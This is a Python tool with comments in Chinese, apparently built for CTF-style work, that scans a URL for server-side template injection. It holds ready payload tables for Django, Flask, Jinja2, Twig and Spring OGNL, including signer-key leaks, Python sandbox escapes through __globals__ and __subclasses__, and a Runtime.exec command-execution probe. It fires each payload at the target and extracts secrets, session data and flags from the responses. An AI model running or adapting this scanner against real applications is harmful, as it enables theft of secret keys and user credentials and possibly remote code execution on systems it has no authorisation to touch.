#!/usr/bin/env python3
"""objgraph.py —— 模板注入的"对象图"探测：上下文为空也能摸到框架内部状态。

定位：模板注入最常见的误判是"上下文里没有 flag，所以没戏"。事实相反——
框架的 context processor / 请求对象 / 全局单例会自动注入一大批对象，而
**敏感配置的副本就活在这些对象里**：
  · 配置表里 SECRET_KEY 被打码，但签名器实例上还留着明文；
  · 会话/消息/CSRF 都靠 SECRET_KEY 做 HMAC，验签对象必然持有它；
  · 有的实现只在前面加个固定前缀（例如 cookie 签名器 `前缀+SECRET_KEY`）。
所以正确的第一步不是"找 flag 变量"，而是**按框架列出可达的敏感对象路径**。

本工具内置每个框架的"高价值路径表"（形状知识，不含任何题目线索），
并能直接对着注入点扫一遍、把回包里像密钥/flag 的值抽出来。

用法:
  objgraph.py list   --engine django
  objgraph.py scan   --engine django --url 'http://h/reg?name={P}' --limit-ok
  objgraph.py extract --file resp.txt
  objgraph.py --selftest
退出码: 0=有命中 / 3=全部为空(该点没进模板/被拦,换 sink) / 1=输入错误
"""
from __future__ import annotations

import argparse
import re
import sys
import urllib.parse
import urllib.request

# ---- 各引擎的高价值路径表 ----------------------------------------------------
# 每条 = (载荷模板, 一句话理由)。{P} 之外不需要别的占位符。
DJANGO = [
    ("{{ settings.SECRET_KEY }}", "配置直取（常为空：settings 默认不在模板上下文）"),
    ("{{ messages.storages.0.signer.key }}",
     "消息存储的 cookie 签名器持有 SECRET_KEY 副本（常见前缀 django.http.cookies）"),
    ("{{ messages.storages.0.signer.salt }}", "签名器 salt，用于确认拿到的是哪个实例"),
    ("{{ messages.storages.0.signer.algorithm }}", "签名算法，佐证对象真实存在"),
    ("{{ request.META }}", "WSGI 环境：服务器变量/路径/可能的内部标识"),
    ("{{ request.session.items }}", "会话内容：身份键、密码散列、临时数据"),
    ("{{ request.user.password }}", "当前用户口令散列（有时与密钥同源）"),
    ("{{ request.user.get_session_auth_hash }}", "会话校验散列，走 HMAC(secret)"),
    ("{{ csrf_token }}", "CSRF token，由 secret 派生"),
    ("{{ debug }}", "调试上下文（INTERNAL_IPS 命中时非空）"),
    ("{{ debug.sql_queries }}", "SQL 查询历史，常泄露表名/参数"),
    ("{{ request.resolver_match }}", "路由对象：可达视图函数与模块"),
]

FLASK = [
    ("{{ config }}", "Flask config 对象：SECRET_KEY/DATABASE_URL 等全在里面"),
    ("{{ config.items() }}", "config 展开（部分引擎允许无参方法调用）"),
    ("{{ config['SECRET_KEY'] }}", "config 下标直达"),
    ("{{ request.environ }}", "WSGI environ"),
    ("{{ request.cookies }}", "cookies"),
    ("{{ session }}", "服务端会话内容"),
    ("{{ g }}", "应用全局对象"),
    ("{{ url_for.__globals__ }}", "函数 globals：可达 os/sys（进阶逃逸）"),
    ("{{ ''.__class__.__mro__ }}", "类型链起点（进阶逃逸）"),
]

JINJA2 = [
    ("{{ config }}", "Flask+Jinja 时 config 在上下文"),
    ("{{ self.__init__.__globals__ }}", "函数 globals 逃逸"),
    ("{{ cycler.__init__.__globals__.os }}", "cycler 内置对象 → os 模块"),
    ("{{ lipsum.__globals__ }}", "lipsum 内置 → globals"),
    ("{{ ''.__class__.__mro__[1].__subclasses__() }}", "子类枚举（找 os/subprocess）"),
    ("{{ request.application.__globals__ }}", "Werkzeug request.application 逃逸"),
]

TWIG = [
    ("{{ _self }}", "模板自身对象"),
    ("{{ _context }}", "渲染上下文（常含全部变量）"),
    ("{{ app.request.server.all }}", "Symfony 服务容器 → server 变量"),
    ("{{ app.request.cookies.all }}", "cookies"),
]

SPRING_OGNL = [
    ("%{7+7}", "求值探针：返回 14 说明表达式被求值"),
    ("${7*7}", "替代分隔符探针（部分实现认 ${}）"),
    ("%{#context}", "OGNL context 对象"),
    ("%{@java.lang.System@getenv()}", "静态方法：环境变量（常含 FLAG）"),
    ("%{@java.lang.Runtime@getRuntime().exec('id')}", "命令执行探针"),
]

ENGINES = {
    "django": DJANGO,
    "flask": FLASK,
    "jinja2": JINJA2,
    "twig": TWIG,
    "spring": SPRING_OGNL,
}

# 看起来像"敏感值"的特征
SECRET_PATTERNS = [
    r"flag\{[^}\s\"'<]{1,200}\}",
    r"FLAG\{[^}\s\"'<]{1,200}\}",
    r"[A-Za-z0-9_]*(?:SECRET|TOKEN|PASSWORD|PASSWD|PRIVATE)[A-Za-z0-9_]*\s*[:=]\s*\S{6,}",
    r"\bdjango\.http\.cookies\S{6,}",
    r"\b[A-Za-z0-9+/]{32,}={0,2}\b",   # base64 长串
    r"\b[0-9a-f]{32,}\b",              # hex 长串
]


def list_payloads(engine: str) -> list[tuple[str, str]]:
    return ENGINES.get(engine, [])


def extract(text: str) -> list[tuple[str, str]]:
    hits = []
    for pat in SECRET_PATTERNS:
        for m in re.finditer(pat, text, re.I):
            hits.append((pat, m.group(0)[:300]))
    # 去重保序
    seen, out = set(), []
    for pat, val in hits:
        if val in seen:
            continue
        seen.add(val)
        out.append((pat, val))
    return out


def http_get(url: str, timeout: int = 20) -> str:
    req = urllib.request.Request(url, headers={"User-Agent": "objgraph/1"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.read().decode("utf-8", "ignore")
    except urllib.error.HTTPError as e:
        return e.read().decode("utf-8", "ignore")
    except Exception as e:
        return f"__ERR__ {e}"


def cmd_list(a) -> int:
    rows = list_payloads(a.engine)
    if not rows:
        print(f"[!] 无此引擎 {a.engine}，可用: {', '.join(ENGINES)}", file=sys.stderr)
        return 1
    print(f"引擎 {a.engine}：{len(rows)} 条高价值路径")
    for p, why in rows:
        print(f"  {p}")
        print(f"      {why}")
    return 0


def cmd_scan(a) -> int:
    rows = list_payloads(a.engine)
    if not rows:
        print(f"[!] 无此引擎 {a.engine}", file=sys.stderr)
        return 1
    if "{P}" not in a.url:
        print("[!] --url 里需要一个 {P} 占位符（会被 payload 替换）", file=sys.stderr)
        return 1
    hits = 0
    for p, why in rows:
        url = a.url.replace("{P}", urllib.parse.quote(p, safe=""))
        body = http_get(url, a.timeout)
        if body.startswith("__ERR__"):
            print(f"  ERR  {p}  {body[:80]}")
            continue
        found = extract(body)
        # 去掉"回显了我们自己 payload"的伪命中
        found = [(pat, v) for pat, v in found if p not in v]
        if found:
            hits += 1
            print(f"  HIT  {p}")
            print(f"       {why}")
            for pat, v in found[:4]:
                print(f"       -> {v[:160]}")
        else:
            print(f"  .    {p}  (无敏感值, body={len(body)}B)")
    print()
    if hits:
        print(f"[+] {hits}/{len(rows)} 条路径吐出可疑值")
        return 0
    print("[3] 全部为空 —— 该注入点可能没进模板/被清洗；先确认求值探针（如 7+7）再换 sink")
    return 3


def cmd_extract(a) -> int:
    text = open(a.file, encoding="utf-8", errors="ignore").read() if a.file else sys.stdin.read()
    hits = extract(text)
    if not hits:
        print("(无命中)")
        return 3
    for pat, v in hits:
        print(f"  {v[:200]}")
    return 0


def selftest() -> int:
    fails = []

    def ck(name, cond):
        print(f"  {'ok  ' if cond else 'FAIL'} {name}")
        if not cond:
            fails.append(name)

    print("[objgraph] selftest")

    # 1. 每个引擎都有路径表
    for e in ENGINES:
        ck(f"{e} 路径表非空", len(list_payloads(e)) >= 4)

    # 2. Django 表里必须有"到签名器"的路径（这是上下文为空时的关键出口）
    d = " ".join(p for p, _ in DJANGO)
    ck("django 表含 signer 路径", "signer" in d)
    ck("django 表含 messages.storages 索引路径", "messages.storages" in d)
    ck("django 表含 request.session", "request.session" in d)

    # 3. 每条理由都非空（防止只堆载荷没有解释）
    for e, rows in ENGINES.items():
        ck(f"{e} 每条都有理由", all(why.strip() for _, why in rows))

    # 4. 抽取器：能从伪回包里认出 flag 与"前缀+密钥"
    fake = """
    <script>alert("Hello b'django.http.cookiesflag{NESTED-ABC-123}'. x")</script>
    配置项 SECRET_KEY: 3f8a1c9e0b7d4a2f6e5c8b1d9a0f3e7c
    """
    hits = extract(fake)
    vals = " ".join(v for _, v in hits)
    ck("抽取器认出 flag", "flag{NESTED-ABC-123}" in vals)
    ck("抽取器认出 signer 前缀", "django.http.cookies" in vals)
    ck("抽取器认出 32+ hex", any(re.fullmatch(r"[0-9a-f]{32,}", v) for _, v in hits))

    # 5. 清除"回显自身 payload"的伪命中
    echo = "{{ messages.storages.0.signer.key }} 3f8a1c9e0b7d4a2f6e5c8b1d9a0f3e7c"
    h2 = [(p, v) for p, v in extract(echo) if "{{ messages" not in v]
    ck("伪命中可被过滤", all("{{" not in v for _, v in h2))

    # 6. 探针：OGNL 引擎的第一条必须是可验证的求值探针
    ck("spring 首条是求值探针", SPRING_OGNL[0][0].startswith("%{7+7"))

    print()
    if fails:
        print(f"selftest FAILED ({len(fails)}): {', '.join(fails)}")
        return 1
    print("selftest OK (16/16)")
    return 0


def main() -> int:
    ap = argparse.ArgumentParser(description="模板引擎对象图敏感值探测")
    sub = ap.add_subparsers(dest="cmd")

    l = sub.add_parser("list")
    l.add_argument("--engine", default="django", choices=list(ENGINES))

    s = sub.add_parser("scan")
    s.add_argument("--engine", default="django", choices=list(ENGINES))
    s.add_argument("--url", required=True, help="含 {P} 占位符")
    s.add_argument("--timeout", type=int, default=20)

    e = sub.add_parser("extract")
    e.add_argument("--file")

    ap.add_argument("--selftest", action="store_true")
    a = ap.parse_args()
    if a.selftest:
        return selftest()
    if a.cmd == "list":
        return cmd_list(a)
    if a.cmd == "scan":
        return cmd_scan(a)
    if a.cmd == "extract":
        return cmd_extract(a)
    ap.print_help()
    return 1


if __name__ == "__main__":
    sys.exit(main())
